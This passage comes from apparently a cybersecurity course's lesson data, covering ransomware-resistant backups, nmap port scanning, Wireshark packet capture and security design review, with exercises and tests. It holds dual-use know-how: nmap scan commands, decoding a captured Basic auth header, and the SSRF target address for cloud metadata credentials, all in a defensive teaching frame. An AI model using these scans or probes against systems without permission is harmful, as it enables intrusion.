        caption: 'Find the last backup before the attack and how much work is lost. That gap can never be longer than your RPO, or the backups are too far apart.',
        code: `from datetime import datetime

backups = ["2026-12-21 00:00", "2026-12-21 06:00", "2026-12-21 12:00"]
attack = datetime.fromisoformat("2026-12-21 17:30")

last_good = max(datetime.fromisoformat(b) for b in backups if datetime.fromisoformat(b) < attack)
print(last_good)           # 2026-12-21 12:00:00
print(attack - last_good)  # 5:30:00`,
      },
      {
        type: 'text',
        md: md(
          '## Backups the attacker cannot delete',
          'An [[immutable backup]] cannot be changed or deleted until its retention time ends. In Amazon S3 Object Lock compliance mode, not even the root user of the account can delete it. An [[air gap|air-gapped]] or offline copy, such as a disconnected disk or tape, cannot be reached over the network at all. Keep the backup system separate too: its own account, its own admins with MFA, and no way for a stolen domain admin password to delete backups. Encrypt the backups, and keep older restore points, because attackers may hide for weeks before they encrypt.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Recovering, and testing before you need it',
          'After an attack: contain it, find out when the attacker first got in, and pick a restore point from **before** that, or you restore their backdoor too. Restore into a clean, isolated environment, close the hole and rotate passwords and keys, then bring systems back in priority order, identity (such as Active Directory) first. None of this works if you have never tried it: run restore drills, measure the real time against your RTO, and check that the restored data is correct.',
        ),
      },
      {
        type: 'code',
        id: 'verify-restore',
        caption: 'A restore drill: compare the SHA-256 of each restored file with the original. A file that is only slightly different is still wrong.',
        code: `import hashlib

original = {"orders.csv": b"id,total;1,20", "users.csv": b"id,name;1,An"}
restored = {"orders.csv": b"id,total;1,20", "users.csv": b"id,name;1,A"}

for name, data in original.items():
    same = hashlib.sha256(data).hexdigest() == hashlib.sha256(restored[name]).hexdigest()
    print(name, "OK" if same else "MISMATCH")
# orders.csv OK
# users.csv MISMATCH`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**AWS Backup** has Vault Lock and **S3** has Object Lock; **Azure Backup** has soft delete and immutable vaults; **Google Cloud Storage** has bucket lock. Databases need their own method: **PostgreSQL** point-in-time recovery from WAL archives (for example with pgBackRest), **MySQL** binary logs. For files, tools like **restic** and **BorgBackup** encrypt and deduplicate backups. A plain `rsync` or a synced folder is not a backup: it copies the damage too.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Ransomware encrypted the file servers, and the backup server was deleted with a domain admin account. How would you redesign backups?” Follow 3-2-1-1-0: one copy immutable (Object Lock) or offline. Put backups in a separate account with separate admins, MFA and no link to the domain. Keep restore points long enough to go back before a hidden attacker arrived. Set RPO and RTO per system with the business, and run restore drills that measure them.',
      },
      {
        type: 'exercise',
        id: 'meets-321',
        title: 'Does it meet 3-2-1?',
        prompt: 'Each copy is a dict with `"media"` and `"offsite"`. Return `True` if there are at least 3 copies, at least 2 different media, and at least 1 copy offsite.',
        starter: `def meets_321(copies):
    # your code here
    pass`,
        tests: `a = {"media": "ssd", "offsite": False}
b = {"media": "hdd", "offsite": False}
c = {"media": "tape", "offsite": True}
assert meets_321([a, b, c]) is True
assert meets_321([a, b]) is False
assert meets_321([a, a, {"media": "ssd", "offsite": True}]) is False
assert meets_321([a, b, b]) is False`,
        hint: 'Combine three checks with `and`: a length, the size of a set of media, and `any(...)`.',
        solution: `def meets_321(copies):
    return len(copies) >= 3 and len({c["media"] for c in copies}) >= 2 and any(c["offsite"] for c in copies)`,
      },
      {
        type: 'exercise',
        id: 'restore-point',
        title: 'Pick the restore point',
        prompt: 'Given backup times and the time the attacker first got in, all as `"YYYY-MM-DD HH:MM"` strings, return the latest backup strictly **before** the compromise, as a string. Return `None` if there is none.',
        starter: `def restore_point(backups, compromised):
    # your code here
    pass`,
        tests: `B = ["2026-12-01 00:00", "2026-12-08 00:00", "2026-12-15 00:00"]
assert restore_point(B, "2026-12-10 09:30") == "2026-12-08 00:00"
assert restore_point(B, "2026-12-08 00:00") == "2026-12-01 00:00"
assert restore_point(B, "2026-11-30 23:00") is None
assert restore_point(B, "2027-01-01 00:00") == "2026-12-15 00:00"`,
        hint: 'Strings in this exact format sort in time order, so you can compare them with `<` and use `max`.',
        solution: `def restore_point(backups, compromised):
    earlier = [b for b in backups if b < compromised]
    return max(earlier) if earlier else None`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'The database is copied to a replica in another region every second. Is that enough instead of backups?', answer: 'No. Replication copies deletes and encrypted data too, within seconds. You still need point-in-time backups that the attacker cannot change.' },
          { question: 'The attacker got in on 3 December and encrypted on 20 December. Why not restore the 19 December backup?', answer: 'It already contains the attacker’s access, such as backdoors or new accounts. Restore from before 3 December, or clean that backup carefully.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NCSC: Principles for ransomware-resistant cloud backups', url: 'https://www.ncsc.gov.uk/guidance/principles-for-ransomware-resistant-cloud-backups' },
      { label: 'NCSC: Offline backups in an online world', url: 'https://www.ncsc.gov.uk/blog-post/offline-backups-in-an-online-world' },
      { label: 'AWS: Locking objects with Object Lock', url: 'https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lock.html' },
      { label: 'NIST glossary: Recovery point objective', url: 'https://csrc.nist.gov/glossary/term/recovery_point_objective' },
    ],
  },
  {
    id: 'cyber-port-scanning',
    title: 'Ports and scanning with nmap',
    summary:
      'Before you can defend a server, you need to know what it shows to the network. Learn how port states work, what a SYN scan does, how to read nmap output, how defenders use scans to find forgotten services, and the rule that you only scan what you are allowed to.',
    minutes: 40,
    videos: [
      { label: 'NetworkChuck: Nmap Tutorial to find Network Vulnerabilities', url: 'https://www.youtube.com/watch?v=4t4kBkMsDbQ' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Scan only what you are allowed to scan',
          'A [[port scan]] asks a machine, port by port, which programs are listening. Scanning machines that are not yours, without written permission, can break the law and the terms of your internet provider, and it looks exactly like the first step of an attack. Practice on your own computer, on lab virtual machines, or on `scanme.nmap.org`, which the Nmap project sets up for this. At work, scan only the hosts and times written in the scope.',
          '',
          '## Ports and their states',
          'A [[port]] number says which program on a machine gets the traffic: 22 SSH, 53 DNS, 80 HTTP, 443 HTTPS, 3389 Windows remote desktop, 5432 PostgreSQL, 6379 Redis. Nmap shows each port in a state. **open**: a program accepts connections. **closed**: the machine answered, but nothing listens there. **filtered**: no answer came back, usually because a [[firewall]] drops the packets. (Nmap has six states in total; these three are the ones you will see most.)',
        ),
      },
      {
        type: 'code',
        id: 'connect-scan',
        caption: 'A connect scan of your own computer: start a listening socket, then try to connect to it before and after it closes. connect_ex returns 0 when the connection works.',
        code: `import socket

server = socket.socket()
server.bind(("127.0.0.1", 0))  # port 0: the OS picks a free port
server.listen()
port = server.getsockname()[1]

def is_open(port):
    with socket.socket() as s:
        s.settimeout(1)
        return s.connect_ex(("127.0.0.1", port)) == 0

print(is_open(port))  # True
server.close()
print(is_open(port))  # False`,
      },
      {
        type: 'text',
        md: md(
          '## What a SYN scan does',
          'Remember the TCP [[handshake]]: SYN, SYN-ACK, ACK. A connect scan (`nmap -sT`) finishes the whole handshake, like the code above. A [[syn scan|SYN scan]] (`nmap -sS`, the default when you run nmap as root or Administrator) only sends the SYN. A SYN-ACK back means **open**, and nmap sends a reset instead of the final ACK. A RST back means **closed**. No answer, even after retries, or an ICMP unreachable error means **filtered**. It is fast and never opens a full connection, but firewalls and intrusion detection still see it.',
        ),
      },
      {
        type: 'diagram',
        caption: 'How nmap reads the answer to one SYN probe.',
        mermaid: `flowchart TD
  A["Send SYN to the port"] --> B{"What comes back?"}
  B -->|SYN-ACK| C["open: send RST, do not finish"]
  B -->|RST| D["closed"]
  B -->|nothing, even after retries| E["filtered"]
  B -->|ICMP unreachable| E`,
      },
      {
        type: 'code',
        id: 'classify',
        caption: 'The same decision as the diagram, in code.',
        code: `def port_state(reply):
    if reply == "SYN-ACK":
        return "open"
    if reply == "RST":
        return "closed"
    return "filtered"

for reply in ["SYN-ACK", "RST", None, "ICMP unreachable"]:
    print(reply, "->", port_state(reply))
# SYN-ACK -> open
# RST -> closed
# None -> filtered
# ICMP unreachable -> filtered`,
      },
      {
        type: 'text',
        md: md(
          '## Reading nmap output',
          '`nmap scanme.nmap.org` scans the 1,000 most common TCP ports. `-p 22,80,443` picks ports, `-p-` scans all 65,535, `-sV` asks each open port which program and version it runs, and `-sU` scans UDP, which is much slower. The output is a table of port, state and service; `-oX` or `-oG` saves it in a format other programs can read. The service name is only a guess from the port number unless you add `-sV`.',
        ),
      },
      {
        type: 'code',
        id: 'parse-output',
        caption: 'Read the port table from nmap output and keep only the open ports.',
        code: `output = """PORT     STATE    SERVICE
22/tcp   open     ssh
80/tcp   open     http
3306/tcp filtered mysql
6379/tcp open     redis"""

for line in output.splitlines()[1:]:
    port, state, service = line.split()
    if state == "open":
        print(port, service)
# 22/tcp ssh
# 80/tcp http
# 6379/tcp redis`,
      },
      {
        type: 'text',
        md: md(
          '## Scanning as a defender',
          'Attackers scan the whole IPv4 internet in minutes, and sites like Shodan and Censys publish what they find. So scan your own public IP ranges from outside, on a schedule, and compare the open ports with the list you expect. Every surprise is a finding: a Redis on 6379 or remote desktop on 3389 open to the world is a classic way in. On your side, many connection attempts to many ports from one IP in a short time is the shape of a scan.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**masscan** and **ZMap** scan huge ranges very fast; **Shodan** and **Censys** let you search scans already done. Inside a machine you do not need to scan at all: `ss -tlnp` on Linux or `netstat -ano` on Windows lists listening ports and their programs, and PowerShell’s `Test-NetConnection host -Port 443` tests one port. In the cloud, review security groups and use the provider’s exposure checks, because a scan only shows what is open at that moment.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“The nightly external scan finds port 6379 open on a production IP. What do you do?” That is Redis, often without a password. Confirm the finding, then block it right away in the security group or firewall. Check the Redis and network logs for connections from outside and whether data was read or changed, and rotate any secrets stored there. Then find why it opened (a wrong rule, drift from infrastructure as code) and add a check so it cannot happen again.',
      },
      {
        type: 'exercise',
        id: 'unexpected-ports',
        title: 'Ports nobody expected',
        prompt: 'Given the open ports found by a scan and the set of ports that should be open, return the unexpected ports, sorted.',
        starter: `def unexpected_ports(found, expected):
    # your code here
    pass`,
        tests: `assert unexpected_ports([443, 22, 6379, 3389], {22, 443}) == [3389, 6379]
assert unexpected_ports([443], {22, 443}) == []
assert unexpected_ports([], {80}) == []`,
        hint: 'A set difference, `set(found) - expected`, then `sorted`.',
        solution: `def unexpected_ports(found, expected):
    return sorted(set(found) - expected)`,
      },
      {
        type: 'exercise',
        id: 'scan-suspects',
        title: 'Who is scanning us?',
        prompt: 'Each event is `(ip, port)`: one connection attempt. Return the sorted IPs that tried at least `min_ports` **different** ports.',
        starter: `def scan_suspects(events, min_ports):
    # your code here
    pass`,
        tests: `E = [("203.0.113.9", 22), ("203.0.113.9", 23), ("203.0.113.9", 80), ("198.51.100.4", 443), ("198.51.100.4", 443), ("198.51.100.4", 443)]
assert scan_suspects(E, 3) == ["203.0.113.9"]
assert scan_suspects(E, 1) == ["198.51.100.4", "203.0.113.9"]
assert scan_suspects([], 2) == []`,
        hint: 'Map each IP to a set of ports, then keep the IPs whose set is big enough.',
        solution: `from collections import defaultdict

def scan_suspects(events, min_ports):
    ports = defaultdict(set)
    for ip, port in events:
        ports[ip].add(port)
    return sorted(ip for ip, p in ports.items() if len(p) >= min_ports)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A SYN to port 3389 gets no answer at all, even after retries. What state does nmap report, and what is the likely reason?', answer: 'filtered. A firewall is probably dropping the packets, so nmap cannot tell whether anything listens there.' },
          { question: 'Why should a company scan its own public IPs from outside?', answer: 'Attackers already do. A scan from outside shows what the internet really sees, so forgotten or misconfigured services are found and closed first.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'Nmap: Port Scanning Basics', url: 'https://nmap.org/book/man-port-scanning-basics.html' },
      { label: 'Nmap: TCP SYN (Stealth) Scan', url: 'https://nmap.org/book/synscan.html' },
      { label: 'Nmap: Legal Issues', url: 'https://nmap.org/book/legal-issues.html' },
      { label: 'Nmap: Port Scanning Techniques', url: 'https://nmap.org/book/man-port-scanning-techniques.html' },
    ],
  },
  {
    id: 'cyber-packet-capture',
    title: 'Reading network traffic with Wireshark',
    summary:
      'Logs say what a program thinks happened; packets show what really went over the wire. Learn what a packet capture is, how to filter thousands of packets down to the few that matter, how to read TCP flags and follow a connection, what TLS hides and what it does not, and how to capture safely.',
    minutes: 40,
    videos: [
      { label: 'Chris Greer: Learn Wireshark! Tutorial for BEGINNERS', url: 'https://www.youtube.com/watch?v=OU-A2EmVrKQ' },
      { label: 'David Bombal: Top 10 Real World Wireshark Filters you need to know', url: 'https://www.youtube.com/watch?v=26MAaX2ldnI' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## What a packet capture is',
          'A [[pcap]] file records every [[packet]] seen on a network interface, with a timestamp. Wireshark opens and decodes it in a window; `tcpdump` and `tshark` do the same on the command line, which is what you use on a server. Captures help with debugging, with learning how protocols work and with investigating incidents. They can also contain passwords, cookies and personal data, so capture only on networks where you have permission, keep the files safe and delete them when you are done.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Capture filters and display filters',
          'A **capture filter** decides what gets saved, before capturing. It uses the tcpdump (BPF) syntax, such as `host 10.0.0.5 and port 443` or `port 53`. A [[display filter]] hides packets after capturing and uses Wireshark’s own syntax: `ip.addr == 10.0.0.5`, `tcp.port == 443`, `dns`, `http.request`, or `tcp.flags.syn == 1 && tcp.flags.ack == 0` for the first packet of every new connection. The two syntaxes are different, so `ip.addr` does not work as a capture filter.',
        ),
      },
      {
        type: 'code',
        id: 'filter-packets',
        caption: 'The display filter ip.addr == 10.0.0.5 && tcp, written in Python: keep TCP packets where the address is the source or the destination.',
        code: `packets = [
    {"no": 1, "src": "10.0.0.5", "dst": "10.0.0.9", "proto": "TCP", "dport": 443},
    {"no": 2, "src": "10.0.0.5", "dst": "8.8.8.8", "proto": "DNS", "dport": 53},
    {"no": 3, "src": "10.0.0.7", "dst": "10.0.0.9", "proto": "TCP", "dport": 22},
    {"no": 4, "src": "10.0.0.9", "dst": "10.0.0.5", "proto": "TCP", "dport": 51000},
]

matches = [p["no"] for p in packets if "10.0.0.5" in (p["src"], p["dst"]) and p["proto"] == "TCP"]
print(matches)  # [1, 4]`,
      },
      {
        type: 'text',
        md: md(
          '## TCP flags and following a connection',
          'Every TCP packet carries flags, stored as bits in one byte: FIN = 1, SYN = 2, RST = 4, ACK = 16. A connection starts with SYN, then SYN + ACK, then ACK; it ends with FIN, or with RST when one side refuses or aborts. Many SYNs to many ports with no reply look like the port scan from the last lesson. In Wireshark, right-click a packet and choose **Follow → TCP Stream** to read the whole conversation as text.',
        ),
      },
      {
        type: 'code',
        id: 'tcp-flags',
        caption: 'Read the flag names from the flags byte with a bitwise AND: flags & bit is not zero when that bit is set.',
        code: `FLAGS = [("FIN", 0x01), ("SYN", 0x02), ("RST", 0x04), ("ACK", 0x10)]

def names(flags):
    return [name for name, bit in FLAGS if flags & bit]

for flags in [0x02, 0x12, 0x10, 0x14]:
    print(hex(flags), names(flags))
# 0x2 ['SYN']
# 0x12 ['SYN', 'ACK']
# 0x10 ['ACK']
# 0x14 ['RST', 'ACK']`,
      },
      {
        type: 'text',
        md: md(
          '## What you can see and what you cannot',
          'Plain HTTP, FTP, Telnet and classic DNS travel as readable text: anyone on the path can see URLs, form fields and passwords. [[tls|TLS]] hides the content, but not everything: IP addresses, ports, timing and sizes are still visible, and usually the server name too, because the browser sends it in the first TLS message (SNI). DNS queries are visible unless they use DNS over HTTPS or TLS. To read your own TLS traffic, give Wireshark the session keys your browser writes to the file in `SSLKEYLOGFILE`.',
        ),
      },
      {
        type: 'code',
        id: 'basic-auth',
        caption: 'HTTP Basic authentication only encodes the password with Base64; it does not encrypt it. Over plain HTTP, anyone with a capture can decode it.',
        code: `import base64

header = "Authorization: Basic YWRtaW46czNjcmV0"
token = header.split()[-1]
print(base64.b64decode(token).decode())  # admin:s3cret`,
      },
      {
        type: 'text',
        md: md(
          '## Finding the interesting packets',
          'Start wide, then narrow down. **Statistics → Conversations** shows which hosts exchanged the most data; **Protocol Hierarchy** shows what kinds of traffic are there. Then look for what does not fit: a large upload to an unknown IP (data theft), connections to the same host at regular times (the malware beacon pattern), very long random-looking DNS names (data hidden in DNS), or many retransmissions (a network problem, not an attack).',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '`tcpdump -i eth0 -w out.pcap port 53` captures on a server; **tshark** applies Wireshark’s display filters on the command line. In Python, **Scapy** can read, build and send packets. **Zeek** turns live traffic into logs of connections, DNS and HTTP requests, which are easier to keep than full captures. In the cloud you usually get **VPC Flow Logs**: who talked to whom, on which port and how many bytes, but no content. AWS Traffic Mirroring can copy full packets when you need them.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How would you check whether an old internal app sends passwords in clear text?” Get permission, then capture on a test machine while logging in with a test account, filtered to the app’s host. If the traffic is plain HTTP, look at the POST request or the Authorization header with Follow TCP Stream. If it is TLS, check the version and the certificate instead. Report the result, recommend TLS with HSTS, and delete the capture, since it contains the test password.',
      },
      {
        type: 'exercise',
        id: 'top-talkers',
        title: 'Top talkers',
        prompt: 'Each packet is `(src, size)`. Return the `n` source addresses that sent the most bytes, biggest first. If two sources sent the same number of bytes, the one that comes first alphabetically goes first.',
        starter: `def top_talkers(packets, n):
    # your code here
    pass`,
        tests: `P = [("10.0.0.5", 1500), ("10.0.0.7", 60), ("10.0.0.5", 1500), ("10.0.0.9", 3000), ("10.0.0.7", 2940)]
assert top_talkers(P, 1) == ["10.0.0.5"]
assert top_talkers(P, 3) == ["10.0.0.5", "10.0.0.7", "10.0.0.9"]
assert top_talkers([], 2) == []`,
        hint: 'Sum sizes in a dict, then sort with the key `(-total, src)` and take the first `n`.',
        solution: `from collections import defaultdict

def top_talkers(packets, n):
    totals = defaultdict(int)
    for src, size in packets:
        totals[src] += size
    return sorted(totals, key=lambda src: (-totals[src], src))[:n]`,
      },
      {
        type: 'exercise',
        id: 'connection-starts',
        title: 'Who opens connections?',
        prompt: 'Each packet is `(src, flags)` with flags as an integer (SYN = 0x02, ACK = 0x10). Return the sorted, unique sources that sent a packet with SYN set and ACK **not** set, which means they started a connection.',
        starter: `def connection_starts(packets):
    # your code here
    pass`,
        tests: `P = [("10.0.0.5", 0x02), ("10.0.0.9", 0x12), ("10.0.0.5", 0x10), ("10.0.0.7", 0x02), ("10.0.0.5", 0x02)]
assert connection_starts(P) == ["10.0.0.5", "10.0.0.7"]
assert connection_starts([("a", 0x12), ("b", 0x10)]) == []
assert connection_starts([]) == []`,
        hint: '`flags & 0x02` is not zero when SYN is set; `flags & 0x10 == 0` means ACK is not set (use brackets around the AND).',
        solution: `def connection_starts(packets):
    return sorted({src for src, flags in packets if flags & 0x02 and not flags & 0x10})`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Your capture is full of HTTPS traffic to one IP. Without the keys, what can you still learn?', answer: 'The IP addresses and ports, when and how much data was sent, and usually the server name from the SNI in the TLS handshake. Not the URLs or the content.' },
          { question: 'Why does ip.addr == 10.0.0.5 fail as a capture filter?', answer: 'Capture filters use the tcpdump (BPF) syntax, such as host 10.0.0.5. ip.addr is display filter syntax, used after capturing.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'Wireshark User’s Guide: Building Display Filter Expressions', url: 'https://www.wireshark.org/docs/wsug_html_chunked/ChWorkBuildDisplayFilterSection.html' },
      { label: 'Wireshark Wiki: Capture Filters', url: 'https://wiki.wireshark.org/CaptureFilters' },
      { label: 'Wireshark Wiki: TLS', url: 'https://wiki.wireshark.org/TLS' },
      { label: 'tcpdump manual', url: 'https://www.tcpdump.org/manpages/tcpdump.1.html' },
    ],
  },
  {
    id: 'cyber-security-review',
    title: 'Security design review',
    summary:
      'Interviews for security and senior engineering roles often give you a design and ask “what could go wrong?”. Learn a repeatable way to answer: draw the data flows, mark the trust boundaries, walk through STRIDE, rank the risks and propose fixes, using everything from this course.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: 10 Principles for Secure by Design', url: 'https://www.youtube.com/watch?v=3l8GwLv2f3E' },
      { label: 'IBM Technology: Cybersecurity Architecture: Five Principles to Follow (and One to Avoid)', url: 'https://www.youtube.com/watch?v=jq_LZ1RFPfU' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## What a design review is',
          'A [[security design review]] looks at a system on paper, before or while it is built, because a flaw found in the design costs far less to fix than one found in production. It is the [[threat model]] from the start of this course, applied to a real design. The Threat Modeling Manifesto sums it up in four questions: What are we working on? What can go wrong? What are we going to do about it? Did we do a good enough job?',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Step 1: draw it and mark the boundaries',
          'Draw a simple [[data flow diagram]]: users, services, data stores and the arrows between them. Then mark every [[trust boundary]], each place where data crosses from less trusted to more trusted: internet to API, API to database, your system to a third party. Also write down the assets (customer data, money, secrets), who the users and admins are, and every entry point. Most problems sit on the boundaries.',
        ),
      },
      {
        type: 'diagram',
        caption: 'A file-sharing app ready for review. Every arrow that crosses a boundary (internet to API, API to storage, worker to the email provider) gets the STRIDE questions.',
        mermaid: `flowchart TD
  A["Browser: untrusted"] -->|HTTPS| B["API behind a WAF"]
  B --> C["Database: users, share links"]
  B --> D["Object storage: uploaded files"]
  B --> E["Queue and worker: scan and thumbnails"]
  E --> F["Email provider: share notifications"]`,
      },
      {
        type: 'text',
        md: md(
          '## Step 2: walk STRIDE at each boundary',
          'For each element and boundary, ask the six [[stride|STRIDE]] questions and name the control from this course. **Spoofing**: is every caller authenticated (sessions, OAuth, MFA, mutual TLS)? **Tampering**: can data be changed (signatures, HMAC, parameterized queries)? **Repudiation**: can we prove who did what (audit logs)? **Information disclosure**: is data encrypted and is access checked on every object? **Denial of service**: are there rate limits and quotas? **Elevation of privilege**: is authorization checked on the server, with least privilege?',
        ),
      },
      {
        type: 'code',
        id: 'stride-map',
        caption: 'A small STRIDE checklist as a dict: each letter maps to the controls you would look for.',
        code: `CONTROLS = {
    "S": "authentication: sessions, OAuth, MFA",
    "T": "integrity: signatures, HMAC, parameterized queries",
    "R": "audit logs users cannot change",
    "I": "encryption and an access check on every object",
    "D": "rate limits and quotas",
    "E": "server-side authorization and least privilege",
}

for letter in "SIE":
    print(letter, "->", CONTROLS[letter])
# S -> authentication: sessions, OAuth, MFA
# I -> encryption and an access check on every object
# E -> server-side authorization and least privilege`,
      },
      {
        type: 'text',
        md: md(
          '## Step 3: rank the risks',
          'A review that calls everything critical helps nobody. Give each finding a [[risk]] score, for example likelihood × impact, each from 1 to 3, and fix the highest first. For each finding write the fix, an owner and a date. Some risks the business will accept: write that down too, with the reason, so the decision is visible later.',
        ),
      },
      {
        type: 'code',
        id: 'rank-risks',
        caption: 'Rank findings by likelihood × impact. sorted is stable, so two findings with the same score keep their order.',
        code: `risks = [
    ("No rate limit on login", 3, 2),
    ("Share links never expire", 2, 3),
    ("Debug endpoint is public", 3, 3),
    ("Logs keep full card numbers", 1, 3),
]

for name, likelihood, impact in sorted(risks, key=lambda r: r[1] * r[2], reverse=True):
    print(likelihood * impact, name)
# 9 Debug endpoint is public
# 6 No rate limit on login
# 6 Share links never expire
# 3 Logs keep full card numbers`,
      },
      {
        type: 'text',
        md: md(
          '## Step 4: a checklist to finish, and how to present it',
          'Before you finish, check the areas from this course: login and sessions, authorization on every object ([[idor|IDOR]]), input and output ([[injection]], [[xss|XSS]], [[ssrf|SSRF]] when the server fetches URLs), secrets, encryption in transit and at rest, logging and alerts, dependencies, backups and recovery, and abuse (bots, cost). In an interview, ask what the system does and what matters most, draw it, walk the boundaries one by one, then give your top three risks with fixes and their trade-offs.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: 'Tools: the **Microsoft Threat Modeling Tool** and **OWASP Threat Dragon** draw diagrams and suggest STRIDE threats; **pytm** writes the threat model as Python code, so it lives next to the system’s code and changes with it. Other methods: **PASTA** (risk-driven, in seven stages), **LINDDUN** (privacy threats) and **attack trees**. Large companies make the review a required step, such as Microsoft’s Security Development Lifecycle.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Users set a profile picture by giving a URL, and the server downloads it. Review this.” The big risk is SSRF: the server could be made to fetch `http://169.254.169.254/` (cloud metadata with credentials) or internal admin pages. Allow only https, resolve the name and block private and internal IP ranges, do not follow redirects blindly, limit size and time, check that the file is really an image, store it in a separate bucket, serve it from a separate domain, and rate limit the feature.',
      },
      {
        type: 'exercise',
        id: 'missing-controls',
        title: 'Missing controls',
        prompt: '`components` maps a component name to the set of controls it has. Return a dict that maps every component that is missing at least one control from `required` to a sorted list of the missing controls. Leave out components that have everything.',
        starter: `def missing_controls(components, required):
    # your code here
    pass`,
        tests: `REQ = {"auth", "logging", "rate limit"}
C = {"api": {"auth", "logging", "rate limit"}, "admin": {"auth"}, "worker": {"logging"}}
assert missing_controls(C, REQ) == {"admin": ["logging", "rate limit"], "worker": ["auth", "rate limit"]}
assert missing_controls({"api": {"auth", "logging", "rate limit", "waf"}}, REQ) == {}
assert missing_controls({}, REQ) == {}`,
        hint: '`required - have` gives the missing controls of one component as a set.',
        solution: `def missing_controls(components, required):
    result = {}
    for name, have in components.items():
        missing = required - have
        if missing:
            result[name] = sorted(missing)
    return result`,
      },
      {
        type: 'exercise',
        id: 'top-risks',
        title: 'Top risks',
        prompt: 'Each risk is `(name, likelihood, impact)`. Return the names of the `n` risks with the highest `likelihood * impact`. When scores are equal, sort those names alphabetically.',
        starter: `def top_risks(risks, n):
    # your code here
    pass`,
        tests: `R = [("b", 3, 2), ("a", 2, 3), ("c", 3, 3), ("d", 1, 1)]
assert top_risks(R, 1) == ["c"]
assert top_risks(R, 3) == ["c", "a", "b"]
assert top_risks([], 2) == []`,
        hint: 'Sort with the key `(-likelihood * impact, name)`, then slice `[:n]`.',
        solution: `def top_risks(risks, n):
    ordered = sorted(risks, key=lambda r: (-r[1] * r[2], r[0]))
    return [name for name, _, _ in ordered[:n]]`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Where in a design do you look first for problems, and why?', answer: 'At the trust boundaries, where data moves from less trusted to more trusted parts, because that is where checks like authentication, validation and authorization must happen.' },
          { question: 'A review finds 20 issues. Why rank them instead of reporting them all as critical?', answer: 'The team cannot fix everything at once. Ranking by likelihood and impact makes sure the most dangerous issues are fixed first and accepted risks are a visible decision.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Threat Modeling Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html' },
      { label: 'Threat Modeling Manifesto', url: 'https://www.threatmodelingmanifesto.org/' },
      { label: 'Microsoft: Threat Modeling Tool threats (STRIDE)', url: 'https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool-threats' },
      { label: 'OWASP: Server-Side Request Forgery Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html' },
    ],
  },
]
